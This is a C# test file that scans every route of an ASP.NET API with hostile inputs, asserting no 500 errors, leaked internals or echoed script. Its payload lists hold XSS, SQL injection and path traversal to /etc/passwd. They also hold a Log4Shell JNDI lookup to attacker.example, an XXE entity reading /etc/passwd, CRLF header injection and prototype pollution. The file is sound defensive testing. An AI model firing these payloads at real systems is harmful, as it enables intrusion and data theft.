using System.Net;
using System.Text;
using System.Text.Json;
using Microsoft.AspNetCore.Mvc.Controllers;
using Microsoft.AspNetCore.Mvc.ModelBinding;
using Microsoft.AspNetCore.Routing;
using Microsoft.Extensions.DependencyInjection;

namespace CircleShift.Tests.Api;

/// <summary>
/// OWASP-style input scan over every registered HTTP route: hostile values in
/// path segments, query strings, JSON bodies, content types and headers, sent
/// by a signed-in admin (the caller who reaches the most code). Whatever the
/// route, the answer is a 4xx/2xx in the JSON envelope (or empty), never a
/// 500, never markup or framework internals, and never the hostile value
/// itself in a form a browser would run.
/// </summary>
public sealed class InputScanTests(InputScanTests.ScanApiFactory factory) : IClassFixture<InputScanTests.ScanApiFactory>
{
    public sealed class ScanApiFactory : AccountsApiFactory;

    private static readonly string[] HostileValues =
    [
        "<script>alert(1)</script>",
        "\"><img src=x onerror=alert(1)>",
        "' OR '1'='1' --",
        "1; DROP TABLE members; --",
        "../../../../etc/passwd",
        "{{7*7}}${7*7}<%= 7*7 %>",
        "${jndi:ldap://attacker.example/a}",
        "\u202Egnp.exe\u200B\uFEFF",
        "-1",
        "99999999999999999999999999",
        "1e309",
        "NaN",
        "%00%0d%0aSet-Cookie:%20x=1",
        "a\r\nX-Injected: 1",
        new string('A', 5000),
    ];

    private static readonly string[] FieldNames =
    [
        "id", "postId", "exchangeId", "memberId", "targetId", "targetKind", "caseId", "circleId", "eventId",
        "title", "body", "description", "displayName", "bio", "email", "password", "timeZoneId", "languages",
        "areaLabel", "visibility", "kind", "category", "skillSlug", "sessionMinutes", "version", "revision",
        "start", "end", "weekday", "startMinute", "endMinute", "windows", "reason", "note", "decision",
        "outcome", "verdict", "role", "clientMessageId", "lastReadSequence", "capacity", "startsAt", "topic", "name",
    ];

    [Fact]
    public async Task Hostile_path_query_and_header_values_never_break_a_route()
    {
        using var caller = await SignedInAdminAsync();
        foreach (var route in Routes())
        {
            foreach (var value in HostileValues)
            {
                // Every route parameter is guid-constrained, so these must not match a handler at all.
                var hostilePath = route.Fill(Uri.EscapeDataString(value));
                await AssertSafeAsync(route, value, await SendAsync(caller, route.Method, hostilePath, JsonBody("{}")));

                var query = string.Join('&', new[] { "q", "limit", "cursor", "kind", "category", "skill", "after", "before", "postId", "status", "topic", "when", "mine" }
                    .Select(name => $"{name}={Uri.EscapeDataString(value)}"));
                await AssertSafeAsync(route, value, await SendAsync(caller, route.Method, $"{route.Fill(Guid.NewGuid().ToString())}?{query}", JsonBody("{}")));
            }

            using var request = new HttpRequestMessage(new HttpMethod(route.Method), route.Fill(Guid.NewGuid().ToString()));
            request.Headers.TryAddWithoutValidation("X-Forwarded-For", "<script>alert(1)</script>");
            request.Headers.TryAddWithoutValidation("X-Forwarded-Proto", "javascript");
            request.Headers.TryAddWithoutValidation("Accept-Language", "' OR 1=1 --");
            request.Headers.TryAddWithoutValidation("User-Agent", "<script>alert(1)</script>");
            if (route.HasBody)
            {
                request.Content = JsonBody("{}");
            }

            await AssertSafeAsync(route, "<script>", await caller.Client.SendAsync(request));
        }
    }

    [Fact]
    public async Task Hostile_and_malformed_bodies_never_break_a_route()
    {
        using var caller = await SignedInAdminAsync();
        foreach (var route in Routes().Where(route => route.HasBody))
        {
            var path = route.Fill(Guid.NewGuid().ToString());
            foreach (var value in HostileValues)
            {
                var asStrings = JsonSerializer.Serialize(FieldNames.ToDictionary(name => name, _ => value));
                await AssertSafeAsync(route, value, await SendAsync(caller, route.Method, path, JsonBody(asStrings)));

                var asArrays = JsonSerializer.Serialize(FieldNames.ToDictionary(name => name, _ => new object[] { value, new { value } }));
                await AssertSafeAsync(route, value, await SendAsync(caller, route.Method, path, JsonBody(asArrays)));
            }

            string[] malformed =
            [
                "", "null", "[]", "\"text\"", "42", "{", "{\"title\":", "{\"title\":\"<script>alert(1)</script>",
                "{\"version\": 1e400, \"revision\": -99999999999999999999}",
                "{\"__proto__\": {\"admin\": true}, \"constructor\": {\"prototype\": {}}}",
                "{\"title\":\"a\",\"title\":\"<script>alert(1)</script>\"}",
                "{\"body\":\"\\ud800\"}",
                new string('[', 200) + new string(']', 200),
                "{" + string.Join(',', Enumerable.Range(0, 2000).Select(i => $"\"f{i}\":{i}")) + "}",
            ];
            foreach (var body in malformed)
            {
                await AssertSafeAsync(route, "<script>", await SendAsync(caller, route.Method, path, JsonBody(body)));
            }

            // Bodies under other content types are refused before any handler reads them.
            foreach (var (mediaType, body) in new[]
            {
                ("text/plain", "<script>alert(1)</script>"),
                ("application/xml", "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>"),
                ("application/x-www-form-urlencoded", "title=%3Cscript%3E&version=1"),
                ("multipart/form-data; boundary=x", "--x\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\n<script>\r\n--x--\r\n"),
            })
            {
                var response = await SendAsync(caller, route.Method, path, new StringContent(body, Encoding.UTF8, mediaType.Split(';')[0]));
                await AssertSafeAsync(route, "<script>", response);
                if (route.ReadsBody)
                {
                    Assert.True((int)response.StatusCode is >= 400 and < 500, $"{route} accepted {mediaType}: {(int)response.StatusCode}");
                }
            }
        }
    }

    [Fact]
    public async Task Unregistered_methods_are_refused_without_internals()
    {
        using var caller = await SignedInAdminAsync();
        foreach (var group in Routes().GroupBy(route => route.Template))
        {
            var path = group.First().Fill(Guid.NewGuid().ToString());
            foreach (var method in new[] { "GET", "POST", "PUT", "DELETE", "PATCH", "TRACE" }.Except(group.Select(route => route.Method)))
            {
                var response = await SendAsync(caller, method, path, JsonBody("{}"));
                await AssertSafeAsync(group.First(), "<script>", response);
                Assert.True((int)response.StatusCode is 404 or 405 or 400, $"{method} {path}: {(int)response.StatusCode}");
            }
        }
    }

    private async Task<ApiSession> SignedInAdminAsync()
    {
        var session = factory.NewSession();
        var memberId = await session.RegisterAsync($"scan-{Guid.NewGuid():N}@example.test", "Scan Admin");
        try
        {
            await factory.MakeFirstAdminAsync(memberId);
        }
        catch (CircleShift.Domain.DomainException)
        {
            // Another test of this fixture already holds the first admin grant;
            // a plain member still reaches every route's input handling.
        }

        await session.SetProfileAsync("Scan Admin", "members", "en");
        return session;
    }

    private IReadOnlyList<ScannedRoute> Routes()
    {
        var routes = factory.Services.GetRequiredService<EndpointDataSource>().Endpoints
            .OfType<RouteEndpoint>()
            .SelectMany(endpoint => (endpoint.Metadata.GetMetadata<HttpMethodMetadata>()?.HttpMethods ?? [])
                .Select(method => new ScannedRoute(
                    method,
                    "/" + endpoint.RoutePattern.RawText!.TrimStart('/'),
                    endpoint.Metadata.GetMetadata<ControllerActionDescriptor>()?.Parameters
                        .Any(parameter => parameter.BindingInfo?.BindingSource == BindingSource.Body) ?? false)))
            // Sign-out ends the caller's session; readiness probes unreachable dependencies (slow, no input).
            .Where(route => route.Template is not "/api/v1/auth/sign-out" and not "/health/ready")
            .Where(route => !route.Template.StartsWith("/openapi", StringComparison.Ordinal))
            .Distinct()
            .OrderBy(route => route.Template, StringComparer.Ordinal)
            .ThenBy(route => route.Method, StringComparer.Ordinal)
            .ToList();
        Assert.True(routes.Count > 60, $"route inventory looks incomplete: {routes.Count}");
        Assert.True(routes.Count(route => route.ReadsBody) > 20, "body-reading routes not recognised");
        return routes;
    }

    private static async Task<HttpResponseMessage> SendAsync(ApiSession caller, string method, string path, HttpContent? body)
    {
        using var request = new HttpRequestMessage(new HttpMethod(method), path);
        if (method is "POST" or "PUT" or "PATCH" or "DELETE")
        {
            request.Content = body;
        }

        return await caller.Client.SendAsync(request);
    }

    private static StringContent JsonBody(string json) => new(json, Encoding.UTF8, "application/json");

    private static async Task AssertSafeAsync(ScannedRoute route, string value, HttpResponseMessage response)
    {
        var text = await response.Content.ReadAsStringAsync();
        var where = $"{route} with {Describe(value)} → {(int)response.StatusCode}: {Clip(text)}";
        Assert.True((int)response.StatusCode < 500, where);
        Assert.DoesNotContain("<script", text, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("<img", text, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("Exception", text, StringComparison.Ordinal);
        Assert.DoesNotContain("   at ", text, StringComparison.Ordinal);
        Assert.DoesNotContain("Npgsql", text, StringComparison.Ordinal);
        Assert.DoesNotContain("System.", text, StringComparison.Ordinal);
        Assert.DoesNotContain("X-Injected", response.Headers.Select(header => header.Key));
        if (text.Length > 0)
        {
            var mediaType = response.Content.Headers.ContentType?.MediaType;
            Assert.True(mediaType is "application/json" or "application/problem+json", $"{where} (content type {mediaType})");
            Assert.True(response.Headers.TryGetValues("X-Content-Type-Options", out var sniff) && sniff.Contains("nosniff"), $"{where} (no nosniff)");
        }
    }

    private static string Describe(string value) => value.Length > 40 ? $"{value[..20]}…({value.Length})" : value;

    private static string Clip(string text) => text.Length > 300 ? text[..300] + "…" : text;

    private sealed record ScannedRoute(string Method, string Template, bool ReadsBody)
    {
        public bool HasBody => Method is "POST" or "PUT" or "PATCH";

        public string Fill(string value)
        {
            var path = Template;
            while (path.IndexOf('{', StringComparison.Ordinal) is var start and >= 0)
            {
                var end = path.IndexOf('}', start);
                path = string.Concat(path.AsSpan(0, start), value, path.AsSpan(end + 1));
            }

            return path;
        }

        public override string ToString() => $"{Method} {Template}";
    }
}
